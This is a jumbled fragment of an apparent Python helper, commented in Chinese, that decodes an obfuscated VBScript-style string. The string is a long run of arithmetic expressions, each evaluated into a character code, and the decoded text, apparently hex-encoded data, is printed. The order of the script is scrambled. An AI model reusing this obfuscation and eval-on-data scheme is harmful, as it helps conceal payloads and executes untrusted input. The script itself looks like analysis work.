4/5736*1761-1660*552100/5521*-4258+4303*-9604+9702*-6937+7035*-6581+6635*-8538+8590*9953-9852*340761/3513*-9205+9254*6777-6728*4244-4196*9358-9261*497124/9206*16065/315*-5434+5468*-5804+5814*-2524+2556*-4576+4608*254656/7958*154720/4835*-4696+4728*274912/8591*9942-9910*-4654+4686*4135-4024*483924/4938*761610/7185*9695-9622*-1819+1929*371105/3227*389992/3362*-228+325*-2273+2383*-133+232*328755/3255*1567-1521*612204/9003*-8517+8618*-4999+5097*-2403+2520*4731-4628*4791-4712*-7865+7977*-1286+1402*-3379+3484*-3843+3954*-3471+3581*-9285+9400*162592/5081*-9046+9107*182688/5709*-2463+2529*9726-9629*-2177+2292*9783-9682*390744/7236*-8846+8898*1166-1097*456-346*-3152+3251*-9177+9288*-1711+1811*2674-2573*6789-6779*74080/2315*264256/8258*-7121+7153*2767-2735*7308-7276*183808/5744*21088/659*51712/1616*1478-1367*743330/7585*943188/8898*5301-5228*8652-8542*-1530+1645*-2257+2373*-1984+2081*6825-6715*4324-4225*1362-1261*422786/9191*-3123+3235*-2665+2782*-3624+3740*207005/2179*-507+517*196000/6125*47616/1488*250144/7817*3931-3899*529506/7674*6657-6549*923565/8031*-2868+2969*23120/2312*176352/5511*-1086+1118*-8995+9027*19712/616*-7611+7680*278-168*-4694+4794*6456-6424*548011/7507*674730/6615*32930/3293*-6660+6729*661176/6122*5275-5160*589840/5840*-275+285*-407+439*2846-2814*3072-3040*215168/6724*-5695+5762*5616-5505*-1844+1954*-4219+4334*607956/5241*-9361+9393*3398-3314*-1010+1124*487620/4644*-8266+8369*567324/5508*6129-6028*598-484*-5082+5166*-3329+3450*7964-7852*-4110+4211*104448/1536*260542/2686*2031-1926*563760/5220*345818/2858*5307-5275*-3083+3144*-9136+9168*241521/4929*62780/6278*-2438+2470*36768/1149*-6312+6344*295520/9235*5771-5704*-5929+6040*5798-5688*-7824+7939*263784/2274*195392/6106*3875-3810*881595/8905*4359-4243*2930-2825*6051-5940*1008260/9166*-8504+8588*-7290+7411*8844-8732*-1859+1960*889-820*-9248+9368*-7272+7373*-6845+6944*6060-6028*394975/6475*298624/9332*-4067+4115*8740-8730*100064/3127*220544/6892*-3211+3243*-4603+4635*399562/4814*310373/3073*9455-9339*-4672+4704*3055-2940*-3860+3961*-8921+9035*5010-4892*-663+768*-9532+9631*7437-7336*1338-1306*3270-3209*6480-6448*209509/3127*9747-9633*4185-4084*-6404+6501*1142716/9851*-1332+1433*202714/2566*3898-3800*-4908+5014*673569/6669*-7210+7309*-7146+7262*7488-7448*300764/8846*6750-6667*8048-7949*395304/3801*895870/8870*999600/9996*959985/8205*-2089+2197*3031-2930*-3619+3665*7392-7309*766893/7593*3303-3189*982350/8325*6586-6481*657657/6643*-7841+7942*-598+632*40385/985*6004-5994*-9953+9985*-3277+3309*9376-9344*-3336+3368*7376-7309*-5504+5601*1026864/9508*9716-9608*-1376+1408*6271-6156*-2171+2272*926-812*8215-8097*29505/281*9279-9180*438239/4339*9819-9773*-1040+1107*-2723+2834*781880/7108*-4541+4651*8400-8299*-912+1011*-5403+5519*-8384+8394*-7275+7307*29216/913*-9835+9867*9922-9890*-5938+6006*3116-3011*275661/2529*3385-3353*3271-3157*3580-3469*8683-8572*387-271*-2104+2174*623265/5615*-5721+5829*456-356*6648-6547*3664-3550*2818-2808*-2747+2779*-6042+6074*19872/621*535-503*-6958+7041*577215/5715*-4999+5115*7683-7651*1116972/9798*-9225+9336*521478/4698*-8249+8365*1062-992*6421-6310*-651+759*497800/4978*446622/4422*-9027+9141*237216/7413*464759/7619*268736/8398*438-323*-1396+1497*-2531+2645*65844/558*4910-4805*-3279+3378*-2396+2497*-3216+3262*-5676+5747*991214/9814*5390-5274*304640/4352*2277-2166*270000/2500*8872-8772*6862-6761*104994/921*343360/8584*3187-3153*3916-3824*223142/6563*5897-5856*26750/2675*-2622+2654*7885-7853*14240/445*-7602+7634*-5798+5866*5684-5579*1060788/9732*-2423+2455*-2969+3085*-2923+3020*-4052+4167*-3779+3886*17952/264*2805-2704*4805-4703*102165/973*645480/5868*5209-5104*60784/524*585795/5579*-9044+9155*-6333+6443*94890/9489*8043-8011*214080/6690*1314-1282*8304-8272*5199-5116*580952/5752*-4257+4373*-9117+9149*449848/3878*7519-7422*2043-1928*972630/9090*-8356+8424*204929/2029*7065-6963*998445/9509*3337-3227*669480/6376*1113136/9596*346710/3302*8540-8429*441760/4016*-2593+2625*-7408+7469*3921-3889*-9356+9471*-3831+3932*7528-7414*-4598+4716*453180/4316*597762/6038*478538/4738*2147-2101*705510/9045*-2533+2634*5449-5330*9545-9461*4846-4749*8410-8295*6066-5959*3805-3765*-147+195*207214/5054*-925+935*-4859+4891*-807+839*-4333+4365*-9927+9959*6229-6161*244020/2324*9726-9617*-8312+8344*573990/5035*1315-1214*841304/8168*3226-3153*591140/5374*8330-8228*127095/1145*49200/4920*232096/7253*-2737+2769*-7237+7269*5012-4980*-352+435*4141-4040*-1128+1244*21952/686*-2753+2867*-7351+7452*501816/4872*-766+839*640970/5827*-5015+5117*1937-1826*1144-1112*-4242+4303*-6652+6684*-6180+6296*-2884+2981*964045/8383*2456-2349*856-788*7117-7016*-8045+8147*4591-4486*156860/1426*-7801+7906*829632/7152*-9460+9565*1080918/9738*-8031+8141*7788-7742*619920/7560*736795/7295*579581/5627*-6972+7077*8097-7982*-8014+8130*-5452+5566*269951/2783*-8595+8711*903945/8609*1226-1115*-4428+4538*4081-4008*3452-3342*-2803+2905*2003-1892*7592-7582*-4073+4105*248192/7756*-4240+4272*-5401+5433*1962-1848*-2951+3052*657861/6387*999-926*524-414*545700/5350*2043-1932*9758-9712*79764/1173*7983-7882*7217-7102*-7376+7475*412110/3615*905520/8624*-4640+4752*4293-4177*977760/9312*6186-6075*532620/4842*712-680*79056/1296*49248/1539*-8622+8656*781490/9194*568736/5078*135500/1355*212915/2195*-6732+6848*3769-3668*-517+551*-4169+4179*-3688+3720*-9286+9318*-9450+9482*-1943+1975*-9882+9996*7808-7707*674032/6544*743-670*-2155+2265*931464/9132*127761/1151*-1403+1449*2357-2292*452439/3867*8697-8581*6374-6270*8066-7955*-9849+9963*-680+712*-6427+6488*-7796+7828*2382-2348*620004/8052*710115/6763*619-520*7732-7618*67488/608*99935/869*8835-8724*10013-9911*436972/3767*291924/8586*2584-2574*220704/6897*-9541+9573*220352/6886*1493-1461*3605-3537*5697-5592*102569/941*140640/4395*6104-5989*8243-8142*4585-4469*-7386+7502*-7759+7864*410740/3734*3632-3529*-2086+2201*12070/1207*-5023+5055*297184/9287*-2820+2852*6805-6773*8057-7974*319362/3162*8369-8253*-6601+6633*2374-2259*712454/7054*4498-4382*603-487*411390/3918*951060/8646*506-403*764175/6645*155552/4861*608109/9969*-5108+5140*-2147+2263*8089-7992*9589-9474*2305-2198*283152/4164*9372-9271*-9295+9397*-3436+3541*-5736+5846*853440/8128*87696/756*-8343+8448*295482/2662*-5521+5631*-9698+9744*325450/2830*3348-3247*2170-2054*-4524+4640*-9433+9538*1051160/9556*-6172+6275*765785/6659*88580/8858*-6749+6781*6681-6649*7504-7472*169664/5302*-126+241*533886/5286*-1338+1454*484880/4180*-6357+6462*-6412+6522*723060/7020*985665/8571*232668/5058*685998/9942*929390/8449*-7449+7546*231476/2362*366444/3393*151096/1496*-6355+6455*-3912+3944*103456/1696*-7113+7145*-107+191*-3402+3516*117468/1004*-6927+7028*-3812+3822*68960/2155*-6625+6657*95680/2990*2126-2094*-5468+5583*-614+715*-2707+2823*-9839+9955*-6488+6593*6466-6356*-1846+1949*-6139+6254*6093-6047*-2644+2727*1952-1836*-1903+2000*2534-2420*34568/298*733149/8427*143728/1382*677912/6712*-6089+6199*506870/7798*946-828*-8220+8317*9920-9815*408132/3779*739-642*-5510+5608*495072/4584*-7339+7440*4779-4747*370392/6072*318656/9958*392028/4667*-9525+9639*775944/6632*-6181+6282*-5227+5237*6704-6672*323-291*5698-5666*159584/4987*338675/2945*658015/6515*7537-7421*6346-6230*-6616+6721*351450/3195*339179/3293*-2400+2515*1237-1191*6629-6557*408030/3886*2020-1920*-1241+1341*-2565+2666*2906-2796*50400/1575*339831/5571*3494-3462*-1108+1178*4813-4716*-8599+8707*4634-4519*-253+354*2384-2374*4513-4481*7116-7084*-5477+5509*3754-3722*-3466+3581*691446/6846*21344/184*6318-6202*-6238+6343*-3846+3956*3784-3681*849735/7389*-5102+5148*-4443+4511*4801-4696*-2585+2700*9411-9314*-6497+6605*710964/6583*714618/6438*-6920+7039*363623/4381*5367-5251*1772-1675*297996/2614*489984/4224*1149-1076*1217-1115*6280-6201*-8948+9058*-5020+5086*7425-7328*836824/7214*-6354+6470*244521/2421*4136-4022*1041915/9923*-7232+7333*1040405/9047*5645-5613*-353+414*129664/4052*6807-6737*-9065+9162*169884/1573*-8666+8781*4731-4630*13240/1324*7677-7645*-3368+3400*6770-6738*4983-4951*589288/8666*-4287+4392*-9567+9676*160864/5027*-3369+3485*-4485+4599*133035/1267*7479-7376*744-641*466620/4620*-3125+3239*7867-7752*-2030+2040*-7154+7186*5561-5529*-8362+8394*-1876+1908*5344-5261*604889/5989*-939+1055*-1669+1701*433028/3733*37392/328*-9874+9979*322699/3133*-1017+1120*182608/1808*1056-942*-1968+2083*66016/2063*206851/3391*254304/7947*964-848*7215-7118*-7535+7650*-2761+2868*-1263+1331*1517-1416*3872-3770*2742-2637*-159+269*271-166*4728-4612*990990/9438*-2618+2729*381150/3465*366482/7967*9213-9097*4578-4464*-7044+7149*732124/7108*264504/2568*894456/8856*1747-1633*-1306+1421*2142-2132*5835-5803*9874-9842*39744/1242*-8302+8334*674152/9914*3220-3115*-9379+9488*1440-1408*-8748+8864*4558-4444*259980/2476*-8799+8902*6259-6156*9993-9892*8025-7911*96930/9693*-1609+1641*163136/5098*-9223+9255*7240-7208*88644/1068*902536/8936*-2985+3101*169024/5282*43268/373*2861-2747*644280/6136*-6276+6379*608833/5911*-1321+1422*-3280+3394*99744/3117*8017-7956*28928/904*806548/6953*-8922+9036*8094-7989*996628/9676*-2526+2629*-6342+6443*491682/4313*76705/667*1677-1631*-4687+4754*9973-9859*9181-9080*2087-1990*184556/1591*202404/2004*-1516+1556*913-858*-4149+4190*-4980+4990*8644-8612*82784/2587*291584/9112*-5861+5893*9929-9861*-8390+8495*356-247*3236-3204*60255/927*648846/6554*4125-4009*7069-6964*4375-4264*81950/745*-9925+9935*297216/9288*-8847+8879*9878-9846*8472-8440*-42+125*9526-9425*4724-4608*305248/9539*-5207+5272*6941-6842*3157-3041*762090/7258*3845-3734*48070/437*-8323+8355*-6411+6472*-8087+8119*-8786+8902*563085/5805*113735/989*832888/7784*-9740+9808*352187/3487*5058-4956*-3765+3870*-6848+6958*7964-7859*1120908/9663*358995/3419*637695/5745*246950/2245*9647-9601*849-784*-1337+1436*5814-5698*-974+1079*3431-3320*1523-1413*-5386+5501*459448/9988*-3966+4033*4227-4113*323099/3199*518659/5347*864548/7453*9446-9345*359480/8987*-9918+9983*-6185+6284*-6323+6439*4155-4050*-1752+1863*686950/6245*9690-9606*1018578/8418*-1329+1441*1339-1238*340239/4931*-3929+4049*-8224+8325*-895+994*6307-6266*-7280+7290*147232/4601*-3422+3454*-1392+1424*315232/9851*376610/5794*-5904+6003*434536/3746*791385/7537*733599/6609*391490/3559*5019-4973*473200/5915*803936/8288*6221-6105*818688/7872*3508-3476*390-329*118720/3710*203456/5984*4719-4620*4415-4357*298448/3244*-3989+4108*92505/881*795190/7229*-3776+3876*9952-9841*-463+582*4670-4555*54556/593*384445/3343*643-522*282785/2459*532092/4587*-1438+1539*59296/544*-4756+4807*-6752+6802*-6918+7010*110979/1121*589254/5406*-364+464*412804/8974*5997-5896*-5600+5720*-8562+8663*288796/8494*19260/1926*5324-5292*-70+102*8667-8635*6093-6061*-8723+8788*6847-6748*7036-6920*400890/3818*217782/1962*-1475+1585*-9645+9691*6549-6452*703836/6174*-868+971*-8096+8213*-3055+3164*2534-2433*-9021+9131*693680/5980*1075250/9350*144352/4511*-1680+1741*122048/3814*18156/534*118346/2518*-3509+3590*5387-5355*3994-3947*-9351+9450*7363-7331*-4501+4535*-1141+1173*629-591*304544/9517*8528-8429*788988/7108*-2603+2712*-8860+8969*-1688+1785*5346-5236*275400/2754*2240-2208*1894-1856*3522-3490*-7319+7353*279680/8740*126763/2587*-3275+3337*3872-3840*3864-3797*-9346+9404*2527-2435*123888/1424*-2066+2171*3169-3059*-7670+7770*5075-4964*5076-4957*758425/6595*-6148+6240*1847-1763*797-696*6039-5930*-4804+4916*-287+379*607614/5106*4514-4409*208450/1895*5290-5190*6831-6720*-7873+7992*33810/294*-7642+7687*485736/4376*268520/2740*-3680+3786*-1844+1945*1435-1336*-4550+4666*-9217+9262*7053-7000*-6767+6819*-1877+1926*960712/9512*15846/278*-1662+1760*6690-6642*336544/6472*-1021+1066*81830/835*6410-6357*4032-3975*52038/531*2911-2866*1466-1414*235445/4805*7653-7601*-2828+2880*4306-4261*-8977+9074*-9328+9430*-8837+8894*724220/7390*-8540+8585*467168/8984*5549-5449*8673-8618*7612-7515*8405-8355*-706+761*465402/4749*-7714+7812*3243-3194*6075-6018*442-340*3072-3024*129950/2825*-8897+9005*-2140+2251*-1767+1870*196512/6141*411150/8223*392088/6324*377-339*1193-1144*4116-4082*4335-4325*3605-3573*4147-4115*9067-9035*-1121+1153*7075-7007*724710/6902*-8030+8139*-636+668*458763/4133*-105+203*5787-5681*-1836+1914*244723/2423*4085-3969*-1124+1168*4832-4800*6477-6401*807747/7277*6435-6332*936390/8918*983-873*130475/1535*-3663+3778*-2889+2990*-9182+9296*2086-2076*4430-4398*-2684+2716*8336-8304*114528/3579*-9699+9782*1232-1131*-559+675*7402-7370*-6643+6754*-7398+7496*-5820+5926*-6420+6498*-1330+1431*-7862+7978*316224/9882*3772-3711*-6289+6321*-3881+3948*-8254+8368*3521-3420*58685/605*838100/7225*829412/8212*81370/1030*669242/6829*1211-1105*-811+912*2632-2533*1925-1809*-5719+5759*7393-7359*-4303+4390*4394-4311*319-220*51984/456*-5030+5135*369824/3302*352756/3041*2081-2035*-4489+4567*-8030+8131*-4352+4468*-1740+1859*3321-3210*8557-8443*2792-2685*-1268+1302*-3644+3685*84970/8497*-5507+5539*7789-7757*-3167+3199*2057-2025*5209-5133*4995-4884*377186/3662*9381-9276*-3508+3618*9537-9452*9827-9712*7809-7708*9428-9314*-9741+9773*-5185+5246*155424/4857*6301-6190*1559-1461*4905-4799*-2785+2863*-1008+1109*-224+340*3260-3214*3434-3349*9951-9836*-6382+6483*3352-3238*276822/3549*3290-3193*4645-4536*5538-5437*12550/1255*287072/8971*3474-3442*-527+559*-3808+3840*-5065+5138*1220-1118*108768/3399*197115/2319*2493-2426*709167/7311*349715/3041*810-709*7218-7178*449084/5909*617-506*1059-956*-5137+5242*992970/9027*682295/8027*4805-4690*-2233+2334*961590/8435*9177-9136*-1449+1481*-1950+2011*274368/8574*6941-6907*-6773+6856*4215-4126*527880/6360*-1023+1107*-7615+7684*187957/2441*1416-1382*1259-1227*8107-8023*141648/1362*-3361+3462*7133-7023*4331-4321*1694-1662*246912/7716*42752/1336*-2389+2421*-5957+6026*680076/6297*334650/2910*-7457+7558*3638-3628*-5655+5687*55232/1726*4330-4298*-1914+1946*472340/6215*670329/6039*9095-8992*-9313+9418*6820-6710*62305/733*409055/3557*-2098+2199*1064988/9342*88288/2759*63440/1040*1250-1218*-9873+9942*-652+761*-5660+5772*242788/2093*1198263/9903*-408+418*-7386+7418*-3696+3728*48128/1504*7884-7852*1803-1734*5080-4970*7638-7538*3077-3045*283094/3878*728280/7140*50300/5030*-2815+2847*180064/5627*-5130+5162*-6798+6830*9189-9122*378882/3906*2639-2531*-9021+9129*315104/9847*449046/3939*491730/4430*5694-5583*-8637+8753*3918-3848*-387+498*-1255+1363*207100/2071*572670/5670*422256/3704*-5788+5834*-3692+3774*-9760+9861*455775/4425*-936+1041*2827-2712*1158492/9987*-5881+5982*872100/7650*489720/5830*-8256+8353*-7937+8052*1237-1130*-8648+8716*858904/8504*7201-7099*-293+398*935440/8504*6073-5968*-3797+3913*4467-4362*-3388+3499*5024-4914*-6729+6769*-9341+9375*2228-2131*-5420+5470*-1261+1312*-6946+7043*-6887+6985*1001011/9911*1224-1175*7252-7152*375705/8349*4177-4129*-8385+8485*-1403+1453*7390-7290*7539-7494*424424/8162*-6199+6251*-8339+8441*-5416+5466*1907-1862*5011-4954*2512-2413*9902-9851*513456/9008*1117-1072*-2692+2749*5125-5072*4600-4546*393210/3855*109197/1103*100929/1979*-4936+4990*290-188*6914-6813*-8116+8217*7285-7186*6452-6402*-886+920*166364/3781*110752/3461*-8891+9007*5265-5168*8076-7961*-747+854*-3937+4005*157156/1556*-8256+8358*654-549*394020/3582*9070-8965*-3053+3169*138600/1320*482628/4348*364320/3312*-8839+8883*-2896+2928*9354-9300*3604-3560*49824/1557*393908/5183*8045-7934*2454-2351*2597-2492*-9361+9471*461210/5426*-889+1004*9254-9153*9887-9773*336644/7651*-5656+5688*269456/6124*-6069+6101*246279/4829*4139-4098*51070/5107*289792/9056*-132+164*-4378+4410*173376/5418*-4847+4914*794042/8186*-5396+5504*309744/2868*288224/9007*1080150/9475*1033521/9311*3539-3428*-4341+4457*290-220*408480/3680*362880/3360*8012-7912*4442-4341*7156-7042*-9891+9937*72896/1072*3146-3045*736668/6821*983235/9735*321320/2770*-8039+8140*3969-3885*6835-6738*2685-2570*-9056+9163*133280/3332*5856-5822*-4168+4265*-3236+3286*400707/7857*-5721+5818*618380/6310*195839/1939*233583/4767*-4598+4698*509-464*9515-9467*638200/6382*416300/8326*-5132+5232*329580/7324*377-325*-1698+1750*265302/2601*-290+340*-1305+1350*499662/8766*6878-6779*414324/8124*294747/5171*3325-3280*3352-3295*140238/2646*9513-9459*4618-4516*853776/8624*6703-6652*6202-6148*-8556+8658*4434-4333*514696/5096*170577/1723*496500/9930*49776/1464*-4722+4766*47712/994*219719/5359*-5115+5125*47265/685*6353-6243*817800/8178*4160/130*125487/1719*198492/1946*-138+148*-9383+9393*4793-4723*-6384+6501*-7963+8073*-6762+6861*344056/2966*2021-1916*-4759+4870*7704-7594*-5404+5436*5678-5608*7087-6982*5444-5336*-2544+2645*12972/188*-955+1075*1024-919*8960-8845*-2458+2574*1985-1870*37440/936*-8450+8520*8947-8842*888732/8229*-7524+7625*6987-6907*481702/4966*6337-6221*2236-2132*-8374+8415*69320/6932*-2172+2204*-4726+4758*229-197*-2886+2918*717618/8646*949198/9398*1000732/8627*5913-5881*6554-6452*5915-5800*9267-9156*243008/7594*165249/2709*2605-2573*644674/9622*-885+999*4274-4173*1248-1151*259028/2233*-5476+5577*200186/2534*7793-7695*-7714+7820*740532/7332*-7278+7377*925796/7981*1159-1119*10033-9999*6224-6141*9621-9522*450642/3953*8192-8087*-8921+9033*521420/4495*7623-7518*-2036+2146*-4546+4649*318458/6923*79730/1139*-6110+6215*928584/8598*-9465+9566*9725-9642*8518-8397*-1160+1275*1132624/9764*183214/1814*813794/7466*8552-8473*-9108+9206*363262/3427*667307/6607*-3707+3806*-1349+1465*-8877+8911*-5013+5054*43980/4398*2815-2783*287872/8996*-5118+5150*2900-2868*330690/4530*4101-3999*8410-8378*9079-8977*40135/349*322011/2901*142278/3093*35840/512*240975/2295*2231-2123*-9625+9726*990-921*-1205+1325*-8166+8271*759690/6606*-2983+3099*4905-4790*-5144+5184*2138-2068*842520/8024*-4879+4987*-7629+7730*732160/9152*418361/4313*-7083+7199*-1622+1726*-3140+3181*5287-5255*423192/5038*2693-2589*7775-7674*-9463+9573*-4825+4835*8414-8382*75744/2367*-3210+3242*1415-1383*1663-1631*124992/3906*28064/877*5894-5862*7044-6974*313215/2983*-7973+8081*3910-3809*638802/9258*-149+269*3992-3887*7541-7426*-3852+3968*-1490+1605*-9728+9789*617874/9222*460614/6979*2276-2165*-8568+8679*-5547+5655*464-424*45668/932*218530/5330*3870-3860*-4096+4128*5254-5222*-1251+1283*5905-5873*8680-8611*-4402+4510*534405/4647*868701/8601*6340-6330*180544/5642*268928/8404*-8639+8671*-5555+5587*4679-4647*-5562+5594*-9818+9850*2392-2360*-1593+1663*-3623+3728*-8445+8553*2882-2781*-7971+8040*-7938+8058*700980/6676*6820-6705*7664-7548*-3447+3562*-8225+8286*4172-4105*2257-2191*6147-6036*-4613+4724*3329-3221*3339-3299*-4288+4336*163221/3981*71550/7155*24800/775*9106-9074*6782-6750*7541-7509*37605/545*-4454+4564*350300/3503*4873-4841*-4547+4620*-474+576*50080/5008*-9463+9532*589050/5355*836400/8364*-9477+9509*521640/7452*4038-3921*-6194+6304*-5880+5979*-7578+7694*275730/2626*555111/5001*266200/2420*8644-8634*-3230+3240*2703-2633*-574+691*-9437+9547*141867/1433*530816/4576*397845/3789*527-416*-4522+4632*1418-1386*5297-5231*-8654+8751*153870/1338*428846/4246*-5328+5382*29276/563*7649-7566*8675-8559*-5607+5721*-2138+2243*219670/1997*8484-8381*-6437+6505*718817/7117*-1577+1676*235320/2120*808800/8088*132815/1315*1262-1222*4779-4713*5922-5801*85312/992*117370/1210*-1795+1903*298464/9327*4310-4192*1141-1074*7526-7415*1010-910*5269-5168*6696-6655*27420/2742*-777+809*-4466+4498*2877-2845*-1456+1488*259375/3125*940007/9307*3238-3122*2852-2820*-2483+2594*1865-1777*8048-7971*-2357+2433*7364-7332*89243/1463*-5186+5218*490239/7317*-6630+6744*4712-4611*-776+873*2210-2094*2893-2792*-5334+5413*860538/8781*-6558+6664*8807-8706*-1247+1346*8066-7950*282560/7064*273190/8035*-2616+2693*229-114*-5323+5443*-8080+8189*5231-5123*-8547+8597*2649-2603*173-105*625-546*238084/3092*906-838*2753-2642*-9182+9281*-9142+9259*233151/2139*2175-2074*9029-8919*9474-9358*68952/2028*267853/6533*-1654+1664*-172+204*4096/128*-7865+7897*7122-7090*-857+940*193516/1916*781376/6736*5572-5540*2535-2424*-8422+8500*5811-5700*228300/2283*-9792+9893*1001-969*-6878+6939*1136-1104*9129-9018*9343-9255*-6423+6500*-7534+7610*228252/4962*-4776+4843*-7727+7841*988992/9792*-5700+5797*895288/7718*-3096+3197*363-294*-5638+5746*6254-6153*2115-2006*862-761*867570/7887*5246-5130*378360/9459*4262-4228*-8385+8483*-6387+6484*5049-4934*-4869+4970*7533-7479*-3053+3105*307224/9036*-9130+9171*-2323+2333*-6705+6737*205216/6413*158624/4957*2832-2800*-3236+3347*-163+241*-5647+5758*4925-4825*8214-8113*-8224+8270*5232-5132*502654/5182*1756-1640*-1290+1387*-4644+4728*5697-5576*470288/4199*-4948+5049*9938-9906*-5157+5218*6709-6677*67864/1996*5789-5691*-9149+9254*9448-9338*6745-6699*83692/854*1683-1586*9524-9409*784871/7771*2747-2693*-6153+6205*-5494+5528*-7376+7386*-7341+7373*-6073+6105*-4692+4724*219328/6854*-1897+2008*328614/4213*-330+441*-6925+7025*4903-4802*-7302+7348*815016/7026*1824-1723*1857-1737*9237-9121*25280/790*7090-7029*-2864+2896*-8746+8864*482-415*3100-2989*-1371+1471*692456/6856*4419-4409*-6149+6181*143872/4496*-5587+5619*2570-2538*-8229+8312*95243/943*-3472+3588*84352/2636*-2793+2859*729645/6949*171050/1555*-1502+1599*8675-8561*109626/906*1786-1703*-2023+2139*794124/6966*349864/3464*-2105+2202*970318/8902*297632/9301*371795/6095*-1885+1917*-1347+1414*-2855+2969*-4017+4118*86039/887*9929-9813*4253-4152*3677-3598*7870-7772*344076/3246*-7407+7508*841104/8496*8524-8408*3732-3692*290904/8556*-4248+4313*300900/4425*-4639+4718*9874-9806*9602-9536*-5545+5591*15604/188*395-279*4885-4771*713464/7064*-9811+9908*654872/6008*5466-5432*7804-7763*18580/1858*5158-5126*370-338*1251-1219*-4436+4468*-9121+9187*5721-5616*-6633+6743*-9562+9659*1068750/9375*-2324+2445*385784/4648*1036-920*671118/5887*-2876+2977*-2305+2402*406788/3732*2151-2105*9603-9519*-6412+6533*-7256+7368*1366-1265*-5777+5809*575413/9433*162112/5066*86730/1770*726-716*2085-2053*-5509+5541*281696/8803*151008/4719*2847-2781*540015/5143*10061-9951*918493/9469*815100/7150*60863/503*2401-2318*712356/6141*-4053+4167*403394/3994*-3576+3673*5104-4995*4160-4114*6998-6919*7209-7097*392991/3891*9058-8948*8086-8076*7299-7267*-7880+7912*3253-3221*1921-1889*386100/5850*3268-3163*-1853+1963*4123-4026*709992/6228*1313-1192*-7443+7526*2988-2872*-819+933*-861+962*3285-3188*-7459+7568*6288-6242*-9565+9652*-8511+8625*337050/3210*-170+286*7075-6974*-7917+7949*4611-4500*555048/7116*576756/5196*695300/6953*9061-8960*-4410+4456*19140/174*-484+595*-5660+5760*-5441+5542*-4893+4977*12342/102*9213-9101*5301-5200*357-257*813130/9455*3494-3397*-4573+4681*-1709+1826*1776-1675*7619-7609*7989-7957*147488/4609*151936/4748*5737-5705*228558/3463*-5515+5620*-7324+7434*-4624+4721*-6835+6949*809369/6689*1164-1081*5876-5760*9939-9825*-8045+8146*6570-6473*-1414+1523*180734/3929*8768-8688*673-562*455745/3963*431655/4111*800864/6904*3646-3541*-7605+7716*538670/4897*3746-3714*61183/1003*-4834+4866*28368/591*-1402+1412*158656/4958*6357-6325*-8733+8765*2106-2074*580668/8798*223335/2127*-7120+7230*824-727*563958/4947*6098-5977*-1198+1281*381756/3291*6797-6683*8148-8047*9185-9088*-4378+4487*5525-5479*339612/4043*-8023+8144*1435-1323*458540/4540*-539+571*6850-6789*5321-5289*276650/5533*-1811+1821*-7722+7754*-4440+4472*214-182*29824/932*231504/5936*-3888+3920*2023-1958*-2528+2636*484488/4486*118336/3698*-2593+2663*594738/5358*36822/323*-9773+9882*935468/9644*9407-9291*66592/2081*5903-5842*475912/7676*264928/8279*8275-8243*231309/1977*205436/1771*-3987+4089*392-347*450016/9184*4908-4854*1356-1248*102515/1015*36000/1125*2187-2142*152448/4764*-4482+4599*1586-1470*4939-4837*9372-9327*-3990+4046*247776/7743*-2757+2802*5824/182*-9456+9573*732656/6316*-6192+6294*-4624+4669*319284/6516*283230/5245*-4311+4419*-7364+7465*1327-1317*309152/9661*9723-9691*-6194+6226*4093-4061*6062-5996*1937-1832*981-871*-9410+9507*-7615+7729*6199-6078*-1433+1516*-6084+6200*-8523+8637*730331/7231*821687/8471*-2265+2374*2286-2240*8930-8863*-4048+4152*9711-9614*1243-1129*221361/2667*-2865+2966*758176/6536*7216-7184*366610/6010*8588-8556*169082/4973*-7442+7559*4160-4044*-1229+1331*7713-7668*466-410*-5244+5278*4159-4149*7479-7447*105952/3311*3504-3472*123232/3851*3735-3669*9520-9423*-9402+9517*242804/2404*7530-7476*3186-3134*8814-8731*1398-1282*5631-5517*418425/3985*5571-5461*9708-9605*-7509+7577*430967/4267*3179-3080*1485-1374*-3082+3182*714777/7077*2580-2548*234057/3837*114688/3584*310992/4712*-4749+4854*-3606+3716*405460/4180*63954/561*6878-6757*6688-6605*523276/4511*632244/5546*-4487+4588*9291-9194*8676-8567*-7882+7928*6127-6045*3572-3471*-1455+1552*8803-8703*11676/139*3189-3088*455520/3796*8275-8159*7488-7478*1638-1606*2982-2950*-77+109*6788-6756*427035/5145*100091/991*609812/5257*-2596+2628*17226/261*1700-1595*467280/4248*705384/7272*6508-6394*8751-8630*2746-2663*5403-5287*6219-6105*74235/735*1123-1026*-7196+7305*22080/690*121268/1988*-854+886*-2508+2586*409368/3688*285360/2460*-2667+2771*-4863+4968*742280/6748*7915-7812*55170/5517*216512/6766*-4190+4222*-394+426*248704/7772*-3551+3634*-1838+1939*544-428*82880/2590*-4743+4854*500370/6415*-3757+3868*1165-1065*724877/7177*4916-4884*6864-6803*1632-1600*-2924+3002*328449/2959*-7324+7440*3892-3788*520800/4960*227-117*-848+951*71210/7121*1775-1706*559680/5088*-1128+1228*3551-3519*505400/7220*611676/5228*-3066+3176*3364-3265*8531-8415*-2188+2293*990342/8922*622380/5658*-8410+8420 " # 分割符号，先进行计算，再转换为字符 delimiter = chr ( int ( 412650 / 9825 )) # 强制转换为整数 # 使用 Python 的 split 方法来模拟 VBScript 的 Split tgCkvHzLfnluUjonbpHlONFeuZDEhZM = DgtsBdJtEpjIlKMcvpKuMkflhSPGhjk . split ( delimiter ) PFdUCUBuebAkdpolqLKtaWRPdRgMinr = "" # 遍历数组并拼接字符串 for ovAMSOWhTVsIBXdbZCDgELLDJUWTVRN in tgCkvHzLfnluUjonbpHlONFeuZDEhZM : PFdUCUBuebAkdpolqLKtaWRPdRgMinr = PFdUCUBuebAkdpolqLKtaWRPdRgMinr + chr ( int ( eval ( ovAMSOWhTVsIBXdbZCDgELLDJUWTVRN ))) # 输出最终结果 print ( PFdUCUBuebAkdpolqLKtaWRPdRgMinr ) |

```
# 假设初始化的字符串

DgtsBdJtEpjIlKMcvpKuMkflhSPGhjk
 
=
 
